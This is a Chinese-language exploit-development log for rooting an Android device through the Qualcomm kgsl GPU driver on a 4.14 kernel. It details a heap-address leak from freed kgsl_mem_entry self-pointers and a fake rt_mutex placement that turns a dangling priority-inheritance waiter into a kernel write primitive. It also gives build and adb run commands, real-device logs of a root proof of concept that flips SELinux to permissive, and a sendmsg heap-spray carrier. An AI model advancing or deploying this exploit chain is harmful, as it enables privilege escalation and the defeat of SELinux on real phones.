# 09 —— 数据侧泄漏打通方案（2026-12-14）

> 目标：给 GhostLock 的 `waiter->lock` 找一个**已知内核地址、内容全零、可写**的假
> `struct rt_mutex`。有了它，`rt_mutex_adjust_prio_chain()` 就能走完并干净返回，
> GhostLock 那条悬空 `pi_blocked_on` 立刻从"DoS"变成可控原语。

## 1. 现有资产（真机已验证）

| 资产 | 证据 |
|---|---|
| kgsl 页级内核读 | `/data/local/tmp/kgslD` 真机输出：`ops=ffffff8c5cfa9a98`、`object=ffffffcc2021a020` |
| KASLR slide | 同一路径，`SH04L_IMAGE_DELTA=-0x800` 自检通过 |
| `current->mm` + slab 页基址 | KernelSnitch（`docs/05`） |
| kmalloc-256/512 可控喷 | `sendmsg/msg_control`、`GPUOBJ_ALLOC`（8192 驻留） |
| kgsl 命令提交面 | `DRAWCTXT_CREATE(flags=0x12)` + `GPU_COMMAND` |

`kgslD` 的机制（`leak/src/adreno_kernel.c`）：把一个 anon 页映射给 GPU，然后把该页的
物理页让给内核 slab（先关 `OBJ_SPRAY` 个 fence、再 `io_setup` 让 kioctx 占位），
再用 `GPU_COMMAND` 写命令把**内核对象的内容**读回用户缓冲。也就是：
**我们能读"自己映射的物理页被谁复用了"的那个对象。**

## 2. 关键发现：`kgsl_mem_entry` 里有自指针（可给出精确堆地址）

`kgsl_mem_entry_create()` 只做 `kzalloc`，不初始化 `work`；
但 `kgsl_mem_entry_put_deferred()`（`drivers/gpu/msm/kgsl.c:2198` 附近）会：

```c
	INIT_WORK(&entry->work, _deferred_put);
	schedule_work(&entry->work);
```

workqueue 执行完会 `list_del_init(&work->entry)` ⇒ **`work.entry.next/prev` 指回自己**。
`_deferred_put()` 之后对象被 `kfree`，但 0x110 处的自指针**留在原地**
（SLUB 的 freelist 指针只覆盖偏移 0）。

于是：**读一页被释放的 `kgsl_mem_entry`，偏移 0x110 的 qword 就是该对象自己的内核 VA。**

`kgsl_mem_entry` 布局（`docs/08` §5）：

```
0x000 kref / memdesc(0x88) / priv_data(0x90) / rb_node(0x98) / id(0xb0) / priv(0xb8)
0x0c0 pending_free / 0x0c4 metadata[65]  ← 用户可控，可全零 ⇒ 假 rt_mutex 首选
0x108 work_struct { data(0x108), entry(0x110), func(0x120) }
0x128 bind_lock / 0x130 bind_tree
```

对象大小 0x138 ⇒ kmalloc-512，一个 4K 页 8 个。

## 3. 假 `struct rt_mutex` 的落点

`struct rt_mutex`（4.14）：`wait_lock`(0x00, spinlock) / `wait_list`(0x08, list_head) / `owner`(0x18)。

把 `waiter->lock` 指向 **某个活着的 `kgsl_mem_entry` 的 `metadata[]`**（= entry + 0xc4）：

- `wait_lock` = 0（metadata 我们填全零）⇒ `try_lock` 成功；
- `wait_list` = 空（next/prev=0，链表操作会写成指向我们自己的节点）；
- `owner` = 0 ⇒ 链在 `rt_mutex_owner(lock) == NULL` 处**干净结束**。

`metadata` 是用户可控字段，被内核写几个指针也无害（我们本来就能改它）。

## 4. 执行步骤

1. `GPUOBJ_ALLOC` 喷 N 个 `kgsl_mem_entry`，metadata 填 0；
2. 挑一个走 `kgsl_mem_entry_put_deferred()` 释放（得到带自指针的空闲槽）；
3. 用 `kgslD` 的页读办法读那一页，取 `obj+0x110` ⇒ **对象 VA** ⇒ 页基址 ⇒ 同页 8 个对象地址；
4. 选一个**活着**的兄弟对象，算 `lock = sibling + 0xc4`；
5. GhostLock：触发 → 画 `waiter->lock = lock`（`LEAK_OBJ` 旋钮）→ `sched_setattr`；
6. 判据：`call_returned=1`（链走完并返回）＝ 打通。

## 5. 风险与退路

- 步骤 3 依赖"被释放对象在页里保持未复用"——用 `CPU_PARTIAL` 控制即可（`kgslD` 已在用这招）；
- 若 `metadata` 处被 `kgsl_mem_entry_destroy()` 清零（它不碰 metadata），或对象被复用，
  就换 `bind_tree`（0x130，全零 8 字节）作落点，`owner` 落在 `entry+0x148`（越界到下一页，
  需确认），或用页内下一个对象；
- 最坏情况退回到用 `dma_fence` 对象（`kgslD` 已给地址）作落点，但它 `+0` 不是 0，
  需要 `lock = fence + 8` 之类的偏移试验。

## 6. 仓库里真正的 exploit 已经能在设备上跑（2026-12-14 14:03）

### 构建配方（没有 Makefile，实测可行）

```bash
CC=$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang
# 1) devices/offsets.h 里引用了 9 个仓库中不存在的设备头，先删掉
# 2) core/target.h 是 k419 模板，覆盖成设备自己的
cp devices/sh04l/target.h core/target.h
# 3) 必须定义 TARGET_CONFIG_H；pipe.c 与 pipe_physrw.c 符号重复，排除旧的
SRC=$(ls core/*.c | grep -v "/pipe.c$")
$CC -O2 -DTARGET_CONFIG_H=\"sh04l/target.h\" -I. -Idevices -Icore -o ghostlock $SRC -pthread
```

注意必须**动态**构建：`miniadb.c` 用 `dlopen`，静态链不起来。

### 真机行为（两次运行一致）

```
[*] kernel: 4.14.190-perf
[+] offsets matched: 4.14.190-perf
[*] init_cred image=ffffff800a62d640 alias=ffffffc0425b5640
[*] == r5g root PoC ==
[*] slide=0xc53800000 kaslr_base=0xffffff8c5b880000
[*] shell task=0xffffffcc89459e00
[*] [1/4] SELinux -> permissive
[*]       target=0xffffff8c5e0a1b08 (kaslr_base+0x2821b08)
[*] current: task=0xffffffcc877d5a00 samples=2272/3744
[*] kernelsnitch: cpu_count=8 stride=0x380 order=3 collisions=4
[*] kernelsnitch: hash_size=2048 threads=8 futexes=32768
[*] baseline 9 ticks ...
[*]   cand i=115 000000672affe398 t=11798 base=9
```

然后 **约 5 秒内内核 panic**（`run_gl.sh` 监测：`DEVICE-GONE at 5s`）。

### 这说明什么

- offset 表、slide 泄漏（kgsl）、`task_struct` 寻址、KernelSnitch 全部在生产链里正常工作；
- 崩溃点在 `[1/4] SELinux -> permissive` 这一步（写入 `selinux_state+1` 附近，
  `target=0xffffff8c5e0a1b08`）——也就是**写原语**本身，与本文档 §1 的判断一致；
- 每次 panic 后设备自动重启，`run_gl.sh` 能在 0.5 s 内发现掉线，不用等超时。

### 结论

仓库的链设计是对的，缺的正是 GhostLock 的写原语能否落地。
用 `run_gl.sh` 可以对照测试任何一次写原语改动：设备掉线即失败，`alive after Ns` 即通过。

## 7. sendmsg 载体已实现（2026-12-14 14:08）

`fops.c` 新增 `sendmsg_paint_waiter()`，把 `pselect_put_waiter_word()` 收集到的
waiter 词按**真实布局**画到 `[T-0x190, T-0x140]`：

| waiter 词 | 目标地址 | 落点 |
|---|---|---|
| w0 | `T-0x190` | `iov[5].iov_len` |
| w1 | `T-0x188` | `iov[6].iov_base` |
| w2 | `T-0x180` | `iov[6].iov_len` |
| w3 | `T-0x178` | `iov[7].iov_base` |
| w4 | `T-0x170` | `iov[7].iov_len` |
| w5..w9 | `T-0x168`..`T-0x140` | `name[0x00,0x08,0x10,0x18,0x20]` |

触发方式：`select()` 之前，若 `CARRIER_SENDMSG=1` 就先调一次 `sendmsg_paint_waiter()`；
`select()` 原样保留，负责阻塞/时序，它画的 120 字节落在 `[T-0x210, T-0x198)`，
与 waiter 不重叠、互不破坏。

构建与运行：

```bash
$CC -O2 -DTARGET_CONFIG_H='"sh04l/target.h"' -I. -Idevices -Icore -o glsm $SRC -pthread
adb push glsm /data/local/tmp/ && adb shell 'cd /data/local/tmp && CARRIER_SENDMSG=1 ./glsm'
```

### 当前阻塞点：mm 泄漏不稳定

带载体的版本两次跑到 `prepare_kernel_page retry 1/24` 就一直在 KernelSnitch
重试循环里（每轮 ~2.5s），**还没走到写入**。设备 60s 存活（不 panic）。
也就是说：载体改动本身没引入崩溃，但现在卡在更前面的一步 ——
`mm_struct` 侧信道泄漏的命中率问题（`docs/05` 记录过它曾经修到 3/3，说明是配置/时序敏感）。

下一步应当在**同一次开机内**先确认 KernelSnitch 能稳定命中，再谈载体验证。
